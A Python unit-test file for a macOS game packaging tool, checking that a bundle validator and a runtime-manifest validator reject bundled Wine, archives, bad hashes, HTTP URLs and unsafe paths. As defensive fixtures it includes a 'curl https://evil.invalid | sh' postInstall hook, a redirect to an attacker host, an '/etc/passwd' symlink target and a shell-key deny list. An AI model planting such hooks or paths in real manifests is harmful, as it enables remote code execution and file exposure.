#!/usr/bin/env python3
"""Unit tests for lightweight universal packaging and runtime manifest validation.

All fixtures are synthetic temporary directories except for read-only copies of
the repository's own manifests and StandardRuntime.swift.
"""

from __future__ import annotations

import copy
import importlib.util
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from typing import Any, Callable, Dict, List, Tuple


TESTS_DIR = Path(__file__).resolve().parent
CI_DIR = TESTS_DIR.parent
REPO_ROOT = TESTS_DIR.parents[2]

sys.path.insert(0, str(CI_DIR))
import lightweight_payload  # noqa: E402


def _load_manifest_validator() -> Any:
    script = CI_DIR / "validate-runtime-manifests.py"
    spec = importlib.util.spec_from_file_location(
        "validate_runtime_manifests", script
    )
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Cannot load {script}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


manifest_validator = _load_manifest_validator()

FEX_MANIFEST = "fex-preview-3.3.0-r18.json"
ROSETTA_MANIFEST = "rosetta-v3.2.2-r17.json"
REQUIRED_MANIFESTS = (FEX_MANIFEST, ROSETTA_MANIFEST)


def _run_py(script: Path, args: List[str]) -> subprocess.CompletedProcess:
    return subprocess.run(
        [sys.executable, "-B", str(script), *args],
        capture_output=True,
        text=True,
        check=False,
    )


def _make_lightweight_app(base: Path) -> Tuple[Path, Path]:
    app = base / "Tortoise WoW.app"
    resources = app / "Contents" / "Resources"
    resources.mkdir(parents=True)

    (app / "Contents" / "Info.plist").write_text("<plist/>", encoding="utf-8")
    (resources / "universal-runtime").write_bytes(b"universal-on-demand\n")

    manifests = resources / "RuntimeManifests"
    manifests.mkdir()
    for name in REQUIRED_MANIFESTS:
        shutil.copyfile(
            REPO_ROOT / "Packaging" / "RuntimeManifests" / name,
            manifests / name,
        )

    (resources / "Audio").mkdir()
    (resources / "Audio" / "wowsilicon-audio.exe").write_bytes(
        b"MZ synthetic audio helper"
    )
    (resources / "turtle.icns").write_bytes(b"icns synthetic icon")
    (resources / "Notices").mkdir()
    (resources / "Notices" / "LICENSE.txt").write_text(
        "synthetic license notice\n", encoding="utf-8"
    )
    return app, resources


def _write_manifest(repo: Path, name: str, data: Dict[str, Any]) -> None:
    path = repo / "Packaging" / "RuntimeManifests" / name
    path.write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")


def _make_synthetic_repo(
    base: Path,
    *,
    include_swift: bool = False,
) -> Path:
    repo = base / "repo"
    manifest_dir = repo / "Packaging" / "RuntimeManifests"
    manifest_dir.mkdir(parents=True)
    for name in REQUIRED_MANIFESTS:
        shutil.copyfile(
            REPO_ROOT / "Packaging" / "RuntimeManifests" / name,
            manifest_dir / name,
        )
    if include_swift:
        services = repo / "Sources" / "WoWSiliconSwift" / "Services"
        services.mkdir(parents=True)
        shutil.copyfile(
            REPO_ROOT
            / "Sources"
            / "WoWSiliconSwift"
            / "Services"
            / "StandardRuntime.swift",
            services / "StandardRuntime.swift",
        )
        provider = (
            REPO_ROOT
            / "Sources"
            / "WoWSiliconSwift"
            / "Services"
            / "RuntimeProvider.swift"
        )
        if provider.is_file():
            shutil.copyfile(provider, services / "RuntimeProvider.swift")
    return repo


def _load_real_manifest(name: str) -> Dict[str, Any]:
    return json.loads(
        (REPO_ROOT / "Packaging" / "RuntimeManifests" / name).read_text(
            encoding="utf-8"
        )
    )


class LightweightPayloadTests(unittest.TestCase):
    def assert_payload_rejected(self, target: Path, needle: str = "") -> None:
        with self.assertRaises(ValueError):
            lightweight_payload.verify(target)
        errors = lightweight_payload.collect_errors(target)
        self.assertTrue(errors)
        if needle:
            self.assertIn(needle.lower(), "\n".join(errors).lower())

    def test_clean_lightweight_app_passes_for_app_and_resources_paths(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            self.assertTrue(lightweight_payload.verify(app))
            self.assertTrue(lightweight_payload.verify(resources))
            self.assertEqual(lightweight_payload.collect_errors(app), [])
            self.assertEqual(lightweight_payload.collect_errors(resources), [])

    def test_missing_contents_resources_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app = Path(tmp) / "Empty.app"
            app.mkdir()
            self.assert_payload_rejected(app, "Contents/Resources")

    def test_verify_raises_with_clear_error_list(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            (resources / "Wine").mkdir()
            with self.assertRaises(ValueError) as context:
                lightweight_payload.verify(app)
            self.assertIn("Wine", str(context.exception))
            self.assertGreaterEqual(
                len(lightweight_payload.collect_errors(app)), 1
            )

    def test_rejects_bundled_wine_directory(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            wine_dir = resources / "Wine" / "bin"
            wine_dir.mkdir(parents=True)
            (wine_dir / "wine").write_bytes(b"#!/bin/sh\n")
            self.assert_payload_rejected(app, "Wine")
            self.assert_payload_rejected(resources, "Wine")

    def test_rejects_bin_wine_and_wineserver_anywhere(self) -> None:
        for relative in (
            "bin/wine",
            "bin/wineserver",
            "Nested/bin/wine",
            "Nested/bin/wineserver",
        ):
            with self.subTest(relative=relative):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    binary = resources / relative
                    binary.parent.mkdir(parents=True, exist_ok=True)
                    binary.write_bytes(b"wine binary")
                    self.assert_payload_rejected(app, "Wine binary")

    def test_rejects_bundled_archives(self) -> None:
        for suffix in (".dmg", ".zip", ".tar", ".tar.gz", ".tar.xz", ".DMG"):
            with self.subTest(suffix=suffix):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    (resources / f"payload{suffix}").write_bytes(b"archive bytes")
                    self.assert_payload_rejected(app, "archive")

    def test_rejects_runtime_specific_patching_subdirectories(self) -> None:
        forbidden = (
            "d9vk",
            "dxvk-kosmickrisp",
            "winerosetta",
            "DllLoader",
            "rosettax87",
            "x87sidecar",
            "libSiliconPatch",
        )
        for name in forbidden:
            with self.subTest(name=name):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    nested = resources / "Patching" / name / "marker.txt"
                    nested.parent.mkdir(parents=True)
                    nested.write_bytes(b"runtime specific")
                    self.assert_payload_rejected(app, "patching")
            with self.subTest(name=name, location="top-level"):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    top = resources / name / "marker.txt"
                    top.parent.mkdir(parents=True)
                    top.write_bytes(b"runtime specific")
                    self.assert_payload_rejected(app, "patching")

    def test_rejects_embedded_upstream_bundle_and_standard_runtime_marker(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            embedded = resources / "WoWSilicon.app" / "Contents" / "Info.plist"
            embedded.parent.mkdir(parents=True)
            embedded.write_text("<plist/>", encoding="utf-8")
            self.assert_payload_rejected(app, "WoWSilicon.app")
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            (resources / "standard-runtime").write_bytes(b"preview-3.3.0-fex\n")
            self.assert_payload_rejected(app, "standard-runtime")

    def test_rejects_temporary_staging_directories(self) -> None:
        for name in ("staging", ".activating-deadbeef", ".replaced-cafebabe"):
            with self.subTest(name=name):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    staging = resources / name / "payload.tmp"
                    staging.parent.mkdir(parents=True)
                    staging.write_bytes(b"staging payload")
                    self.assert_payload_rejected(app, "staging")

    def test_rejects_missing_or_invalid_marker(self) -> None:
        for case in ("missing", "wrong-content", "empty", "directory"):
            with self.subTest(case=case):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    marker = resources / "universal-runtime"
                    if case == "missing":
                        marker.unlink()
                    elif case == "wrong-content":
                        marker.write_bytes(b"preview-3.3.0-fex\n")
                    elif case == "empty":
                        marker.write_bytes(b"")
                    else:
                        marker.unlink()
                        marker.mkdir()
                    self.assert_payload_rejected(app, "marker")

    def test_rejects_missing_or_invalid_manifests(self) -> None:
        for name in REQUIRED_MANIFESTS:
            with self.subTest(name=name, case="missing"):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    (resources / "RuntimeManifests" / name).unlink()
                    self.assert_payload_rejected(app, "Missing required file")
            with self.subTest(name=name, case="invalid-json"):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    (resources / "RuntimeManifests" / name).write_text(
                        "{not valid json", encoding="utf-8"
                    )
                    self.assert_payload_rejected(app, "Invalid JSON")
            with self.subTest(name=name, case="empty"):
                with tempfile.TemporaryDirectory() as tmp:
                    app, resources = _make_lightweight_app(Path(tmp))
                    (resources / "RuntimeManifests" / name).write_bytes(b"")
                    self.assert_payload_rejected(app, "empty")

    def test_rejects_missing_empty_or_nonregular_shared_files(self) -> None:
        for relative in ("Audio/wowsilicon-audio.exe", "turtle.icns"):
            for case in ("missing", "empty", "directory"):
                with self.subTest(relative=relative, case=case):
                    with tempfile.TemporaryDirectory() as tmp:
                        app, resources = _make_lightweight_app(Path(tmp))
                        target = resources / relative
                        target.unlink()
                        if case == "empty":
                            target.write_bytes(b"")
                        elif case == "directory":
                            target.mkdir()
                        self.assert_payload_rejected(app, relative)

    def test_rejects_symlinked_required_file_and_escaping_symlink(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            app, resources = _make_lightweight_app(base)
            outside = base / "outside.bin"
            outside.write_bytes(b"outside bundle content")
            try:
                os.symlink(outside, resources / "escape-link")
            except (OSError, NotImplementedError) as exc:
                self.skipTest(f"symlinks unavailable on this host: {exc}")
            self.assert_payload_rejected(app, "escapes bundle root")
        with tempfile.TemporaryDirectory() as tmp:
            app, resources = _make_lightweight_app(Path(tmp))
            other_icon = resources / "other.icns"
            other_icon.write_bytes(b"inside icon")
            try:
                (resources / "turtle.icns").unlink()
                os.symlink(other_icon, resources / "turtle.icns")
            except (OSError, NotImplementedError) as exc:
                self.skipTest(f"symlinks unavailable on this host: {exc}")
            self.assert_payload_rejected(app, "symlink")

    def test_cli_pass_reports_json_and_size(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            app, resources = _make_lightweight_app(base)
            json_out = base / "reports" / "lightweight.json"
            proc = _run_py(
                CI_DIR / "lightweight_payload.py",
                [str(app), "--json-out", str(json_out), "--measure"],
            )
            self.assertEqual(proc.returncode, 0, msg=proc.stdout + proc.stderr)
            self.assertIn("App size:", proc.stdout)
            self.assertIn("bytes", proc.stdout)
            report = json.loads(json_out.read_text(encoding="utf-8"))
            self.assertTrue(report["ok"])
            self.assertEqual(report["errorCount"], 0)
            self.assertEqual(report["errors"], [])
            self.assertGreater(report["size"]["totalBytes"], 0)
            self.assertGreaterEqual(report["size"]["fileCount"], 5)

            proc_resources = _run_py(
                CI_DIR / "lightweight_payload.py", [str(resources)]
            )
            self.assertEqual(
                proc_resources.returncode,
                0,
                msg=proc_resources.stdout + proc_resources.stderr,
            )

    def test_cli_failure_exits_1_with_error_list_and_json(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            app, resources = _make_lightweight_app(base)
            (resources / "Wine").mkdir()
            json_out = base / "lightweight-failure.json"
            proc = _run_py(
                CI_DIR / "lightweight_payload.py",
                [str(app), "--json-out", str(json_out), "--measure"],
            )
            self.assertEqual(proc.returncode, 1)
            combined = proc.stdout + proc.stderr
            self.assertIn("Wine", combined)
            self.assertIn("ERROR:", combined)
            report = json.loads(json_out.read_text(encoding="utf-8"))
            self.assertFalse(report["ok"])
            self.assertGreaterEqual(report["errorCount"], 1)
            self.assertTrue(any("Wine" in err for err in report["errors"]))
            self.assertIn("size", report)


class RuntimeManifestValidatorTests(unittest.TestCase):
    def test_real_repo_manifests_pass_and_cli_reports_ok(self) -> None:
        errors = manifest_validator.validate_repo(REPO_ROOT)
        self.assertEqual(errors, [])
        self.assertEqual(manifest_validator.collect_errors(REPO_ROOT), [])
        with tempfile.TemporaryDirectory() as tmp:
            json_out = Path(tmp) / "manifests.json"
            proc = _run_py(
                CI_DIR / "validate-runtime-manifests.py",
                ["--json-out", str(json_out)],
            )
            self.assertEqual(proc.returncode, 0, msg=proc.stdout + proc.stderr)
            report = json.loads(json_out.read_text(encoding="utf-8"))
            self.assertTrue(report["ok"])
            self.assertEqual(report["errorCount"], 0)
            self.assertEqual(report["errors"], [])
            self.assertGreaterEqual(report["manifestCount"], 2)
            for name in REQUIRED_MANIFESTS:
                self.assertIn(name, report["manifests"])

    def test_synthetic_repo_without_swift_passes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _make_synthetic_repo(Path(tmp))
            self.assertEqual(manifest_validator.validate_repo(repo), [])

    def test_validate_manifest_accepts_real_manifests(self) -> None:
        for name in REQUIRED_MANIFESTS:
            with self.subTest(name=name):
                data = _load_real_manifest(name)
                self.assertEqual(
                    manifest_validator.validate_manifest(data, name), []
                )

    def test_forbidden_shell_keys_rejected_recursively(self) -> None:
        forbidden_keys = (
            "command",
            "shell",
            "script",
            "exec",
            "installScript",
            "postInstall",
            "preInstall",
            "hooks",
        )
        for key in forbidden_keys:
            with self.subTest(key=key):
                data = _load_real_manifest(FEX_MANIFEST)
                data["extractionLayout"][key] = "echo pwned"
                errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
                self.assertTrue(errors)
                self.assertIn(key, "\n".join(errors))
        data = _load_real_manifest(FEX_MANIFEST)
        data["licenseAttribution"]["components"].append(
            {"nested": {"postInstall": "curl https://evil.invalid | sh"}}
        )
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("postInstall", "\n".join(errors))

    def test_http_url_rejected(self) -> None:
        data = _load_real_manifest(FEX_MANIFEST)
        data["downloadURL"] = data["downloadURL"].replace("https://", "http://", 1)
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("https", "\n".join(errors).lower())

    def test_download_url_host_prefix_credentials_and_extension_rejected(self) -> None:
        base = _load_real_manifest(FEX_MANIFEST)
        original_url = base["downloadURL"]

        def host_mutation(data: Dict[str, Any]) -> None:
            data["downloadURL"] = original_url.replace(
                "https://github.com/", "https://evil.example/"
            )

        def credentials_mutation(data: Dict[str, Any]) -> None:
            data["downloadURL"] = original_url.replace(
                "https://github.com/", "https://user:pass@github.com/"
            )

        def prefix_mutation(data: Dict[str, Any]) -> None:
            data["downloadURL"] = original_url.replace(
                "/WoWSilicon/WoWSilicon/releases/download/",
                "/attacker/fork/releases/download/",
            )

        def extension_mutation(data: Dict[str, Any]) -> None:
            data["downloadURL"] = original_url.replace(".zip", ".tar")
            data["archiveFilename"] = "WoWSilicon_3.3.0_Preview.tar"

        def format_mutation(data: Dict[str, Any]) -> None:
            data["archiveFormat"] = "dmg"

        cases = (
            ("host", host_mutation, "host"),
            ("credentials", credentials_mutation, "credentials"),
            ("prefix", prefix_mutation, "path must start"),
            ("extension", extension_mutation, "extension"),
            ("format", format_mutation, "extension"),
        )
        for label, mutator, needle in cases:
            with self.subTest(case=label):
                data = copy.deepcopy(base)
                mutator(data)
                errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
                self.assertTrue(errors)
                self.assertIn(needle, "\n".join(errors).lower())

    def test_wrong_and_malformed_sha_rejected(self) -> None:
        cases: List[Tuple[str, str, Callable[[Dict[str, Any]], None], str]] = [
            (
                "archive-wrong-valid-hex",
                FEX_MANIFEST,
                lambda data: data.__setitem__("archiveSHA256", "0" * 64),
                "archiveSHA256",
            ),
            (
                "archive-uppercase",
                FEX_MANIFEST,
                lambda data: data.__setitem__("archiveSHA256", "B" * 64),
                "SHA-256",
            ),
            (
                "archive-short",
                FEX_MANIFEST,
                lambda data: data.__setitem__("archiveSHA256", "abc123"),
                "SHA-256",
            ),
            (
                "wine-pin-wrong-valid-hex",
                FEX_MANIFEST,
                lambda data: data["requiredWineFiles"][0].__setitem__(
                    "sha256", "0" * 64
                ),
                "verified pin",
            ),
            (
                "dxvk-pin-wrong-valid-hex",
                FEX_MANIFEST,
                lambda data: data["requiredPatchingFiles"][1].__setitem__(
                    "sha256", "f" * 64
                ),
                "dxvk-kosmickrisp",
            ),
            (
                "rosetta-archive-wrong",
                ROSETTA_MANIFEST,
                lambda data: data.__setitem__("archiveSHA256", "a" * 64),
                "archiveSHA256",
            ),
        ]
        for label, name, mutator, needle in cases:
            with self.subTest(case=label):
                data = _load_real_manifest(name)
                mutator(data)
                errors = manifest_validator.validate_manifest(data, name)
                self.assertTrue(errors)
                self.assertIn(needle.lower(), "\n".join(errors).lower())

    def test_rosetta_malformed_binary_minos_and_14_0_rejected(self) -> None:
        data = _load_real_manifest(ROSETTA_MANIFEST)
        data["minimumMacOSVersion"] = "14.0"
        errors = manifest_validator.validate_manifest(data, ROSETTA_MANIFEST)
        self.assertTrue(errors)
        joined = "\n".join(errors)
        self.assertIn("14.0", joined)
        self.assertIn("26.2", joined)

        for path, value in (
            ("bin/wine", "14.0.0"),
            ("lib/external/libvulkan_kosmickrisp.dylib", "26.2.0"),
        ):
            with self.subTest(path=path):
                data = _load_real_manifest(ROSETTA_MANIFEST)
                data["measuredBinaryMinOS"][path] = value
                errors = manifest_validator.validate_manifest(
                    data, ROSETTA_MANIFEST
                )
                self.assertTrue(errors)
                self.assertIn("measuredBinaryMinOS", "\n".join(errors))

        data = _load_real_manifest(FEX_MANIFEST)
        data["minimumMacOSVersion"] = "26.4"
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("minimumMacOSVersion", "\n".join(errors))

    def test_traversal_and_unsafe_paths_rejected(self) -> None:
        bad_paths = (
            "../escape",
            "/absolute/path",
            "a/../../b",
            "a\\b",
            "C:/evil",
            "foo\0bar",
            "a//b",
            "trailing/",
        )
        for bad in bad_paths:
            with self.subTest(bad=bad):
                data = _load_real_manifest(FEX_MANIFEST)
                data["requiredWineFiles"][0]["relativePath"] = bad
                errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
                self.assertTrue(errors)
                self.assertIn("unsafe", "\n".join(errors).lower())

        data = _load_real_manifest(FEX_MANIFEST)
        data["requiredWineDirectories"][0] = "../Wine"
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("unsafe", "\n".join(errors).lower())

        data = _load_real_manifest(ROSETTA_MANIFEST)
        data["requiredPatchingFiles"][0]["relativePath"] = "..\\evil.exe"
        errors = manifest_validator.validate_manifest(data, ROSETTA_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("unsafe", "\n".join(errors).lower())

    def test_fex_exact_pins_rejected_when_changed(self) -> None:
        cases: List[Tuple[str, Callable[[Dict[str, Any]], None], str]] = [
            (
                "archive-bytes",
                lambda data: data.__setitem__(
                    "expectedArchiveBytes", data["expectedArchiveBytes"] + 1
                ),
                "expectedArchiveBytes",
            ),
            (
                "archive-sha",
                lambda data: data.__setitem__("archiveSHA256", "c" * 64),
                "archiveSHA256",
            ),
            (
                "bin-wine-arch-must-be-null",
                lambda data: data["requiredWineFiles"][0].__setitem__(
                    "requiredArch", "arm64"
                ),
                "bin/wine",
            ),
            (
                "wine-app-macho-arm64",
                lambda data: data["requiredWineFiles"][1].__setitem__(
                    "requiredArch", None
                ),
                "wine.app",
            ),
            (
                "dxvk-capability-hash",
                lambda data: data["graphicsCapabilities"].__setitem__(
                    "dxvkD3D9SHA256", "1" * 64
                ),
                "dxvkD3D9SHA256",
            ),
            (
                "dxvk-pin-hash",
                lambda data: data["requiredPatchingFiles"][1].__setitem__(
                    "sha256", "2" * 64
                ),
                "dxvk-kosmickrisp",
            ),
        ]
        for label, mutator, needle in cases:
            with self.subTest(case=label):
                data = _load_real_manifest(FEX_MANIFEST)
                mutator(data)
                errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
                self.assertTrue(errors)
                self.assertIn(needle.lower(), "\n".join(errors).lower())

    def test_rosetta_exact_pins_rejected_when_changed(self) -> None:
        for label, key, value in (
            ("bytes", "expectedArchiveBytes", 160097682),
            ("sha", "archiveSHA256", "d" * 64),
        ):
            with self.subTest(case=label):
                data = _load_real_manifest(ROSETTA_MANIFEST)
                data[key] = value
                errors = manifest_validator.validate_manifest(
                    data, ROSETTA_MANIFEST
                )
                self.assertTrue(errors)
                self.assertIn(key.lower(), "\n".join(errors).lower())

    def test_schema_version_required_keys_and_types_rejected(self) -> None:
        data = _load_real_manifest(FEX_MANIFEST)
        data["schemaVersion"] = 1
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("schemaVersion", "\n".join(errors))

        data = _load_real_manifest(FEX_MANIFEST)
        del data["downloadURL"]
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("downloadURL", "\n".join(errors))

        data = _load_real_manifest(FEX_MANIFEST)
        data["expectedArchiveBytes"] = "199199827"
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("expectedArchiveBytes", "\n".join(errors))

        data = _load_real_manifest(FEX_MANIFEST)
        data["upstreamCommitSHA"] = "ABC123"
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("upstreamCommitSHA", "\n".join(errors))

        data = _load_real_manifest(ROSETTA_MANIFEST)
        data["wineCommitSHA"] = "z" * 40
        errors = manifest_validator.validate_manifest(data, ROSETTA_MANIFEST)
        self.assertTrue(errors)
        self.assertIn("wineCommitSHA", "\n".join(errors))

    def test_missing_required_manifest_file_and_invalid_json_fail(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _make_synthetic_repo(Path(tmp))
            (repo / "Packaging" / "RuntimeManifests" / ROSETTA_MANIFEST).unlink()
            errors = manifest_validator.validate_repo(repo)
            self.assertTrue(errors)
            self.assertIn("Missing required runtime manifest", "\n".join(errors))
        with tempfile.TemporaryDirectory() as tmp:
            repo = _make_synthetic_repo(Path(tmp))
            (
                repo / "Packaging" / "RuntimeManifests" / FEX_MANIFEST
            ).write_text("{broken json", encoding="utf-8")
            errors = manifest_validator.validate_repo(repo)
            self.assertTrue(errors)
            self.assertIn("invalid json", "\n".join(errors).lower())

    def test_cross_check_standard_runtime_swift_present_matches_and_mutations_fail(
        self,
    ) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _make_synthetic_repo(Path(tmp), include_swift=True)
            self.assertEqual(manifest_validator.validate_repo(repo), [])
            swift = (
                repo
                / "Sources"
                / "WoWSiliconSwift"
                / "Services"
                / "StandardRuntime.swift"
            )
            original = swift.read_text(encoding="utf-8")

            sha_mutated = original.replace(
                "b9d7c9606c526903da017066dc643b656517fef368a3d14f39c1d7a417392e8a",
                "0" * 64,
                1,
            )
            self.assertNotEqual(sha_mutated, original)
            swift.write_text(sha_mutated, encoding="utf-8")
            errors = manifest_validator.validate_repo(repo)
            self.assertTrue(errors)
            self.assertIn("StandardRuntime.swift", "\n".join(errors))
            self.assertIn("sha256", "\n".join(errors).lower())

            bytes_mutated = original.replace("199_199_827", "199_199_828", 1)
            self.assertNotEqual(bytes_mutated, original)
            swift.write_text(bytes_mutated, encoding="utf-8")
            errors = manifest_validator.validate_repo(repo)
            self.assertTrue(errors)
            self.assertIn("bytes", "\n".join(errors).lower())

            min_mutated = original.replace(
                'minimumMacOSVersion: "26.2"',
                'minimumMacOSVersion: "14.0"',
                1,
            )
            self.assertNotEqual(min_mutated, original)
            swift.write_text(min_mutated, encoding="utf-8")
            errors = manifest_validator.validate_repo(repo)
            self.assertTrue(errors)
            self.assertIn("minimumMacOSVersion", "\n".join(errors))

    def test_cli_failure_with_synthetic_postinstall_and_http_url(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            repo = _make_synthetic_repo(base)
            data = _load_real_manifest(FEX_MANIFEST)
            data["extractionLayout"]["postInstall"] = "echo pwned"
            data["downloadURL"] = data["downloadURL"].replace(
                "https://", "http://", 1
            )
            _write_manifest(repo, FEX_MANIFEST, data)
            json_out = base / "manifest-failure.json"
            proc = _run_py(
                CI_DIR / "validate-runtime-manifests.py",
                [
                    "--repo-root",
                    str(repo),
                    "--json-out",
                    str(json_out),
                ],
            )
            self.assertEqual(proc.returncode, 1)
            combined = proc.stdout + proc.stderr
            self.assertIn("postInstall", combined)
            self.assertIn("https", combined.lower())
            report = json.loads(json_out.read_text(encoding="utf-8"))
            self.assertFalse(report["ok"])
            self.assertGreaterEqual(report["errorCount"], 1)
            self.assertTrue(
                any("postInstall" in err for err in report["errors"])
            )

    def test_v3_version_lock_fields_and_escaping_symlinks_rejected(self) -> None:
        data = _load_real_manifest(FEX_MANIFEST)
        data["pinnedSymlinkTargets"]["bin/escape"] = "../../../../etc/passwd"
        errors = manifest_validator.validate_manifest(data, FEX_MANIFEST)
        self.assertTrue(any("escapes or resolves to runtime root" in err for err in errors))

        data2 = _load_real_manifest(ROSETTA_MANIFEST)
        data2["guestArchitectures"] = ["powerpc"]
        errors2 = manifest_validator.validate_manifest(data2, ROSETTA_MANIFEST)
        self.assertTrue(any("guestArchitectures" in err for err in errors2))

        data3 = _load_real_manifest(ROSETTA_MANIFEST)
        data3["recoverySources"][0]["kind"] = "random_mirror"
        errors3 = manifest_validator.validate_manifest(data3, ROSETTA_MANIFEST)
        self.assertTrue(any("recoverySources" in err for err in errors3))

    def test_lightweight_payload_rejects_dll_and_runtime_lock(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            app_root, resources = _make_lightweight_app(Path(tmp))
            (resources / "d3d9.dll").write_bytes(b"dll")
            (resources / "arm64-runtime-lock.json").write_text("{}", encoding="utf-8")
            (resources / "extra.7z").write_bytes(b"7z")
            errors = lightweight_payload.collect_errors(app_root)
            joined = "\n".join(errors)
            self.assertIn("d3d9.dll", joined)
            self.assertIn("arm64-runtime-lock.json", joined)
            self.assertIn(".7z", joined)

    def test_cross_check_detects_standard_runtime_revision_drift(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _make_synthetic_repo(Path(tmp), include_swift=True)
            fex = _load_real_manifest(FEX_MANIFEST)
            rosetta = _load_real_manifest(ROSETTA_MANIFEST)
            swift_path = repo / "Sources" / "WoWSiliconSwift" / "Services" / "StandardRuntime.swift"
            swift_text = swift_path.read_text(encoding="utf-8")
            swift_text = swift_text.replace("runtimeRevision: 18,", "runtimeRevision: 99,", 1)
            swift_path.write_text(swift_text, encoding="utf-8")
            errors: List[str] = []
            manifest_validator._cross_check_standard_runtime(
                repo,
                [(FEX_MANIFEST, fex), (ROSETTA_MANIFEST, rosetta)],
                errors,
            )
            self.assertTrue(any("runtimeRevision" in err for err in errors))


if __name__ == "__main__":
    unittest.main()
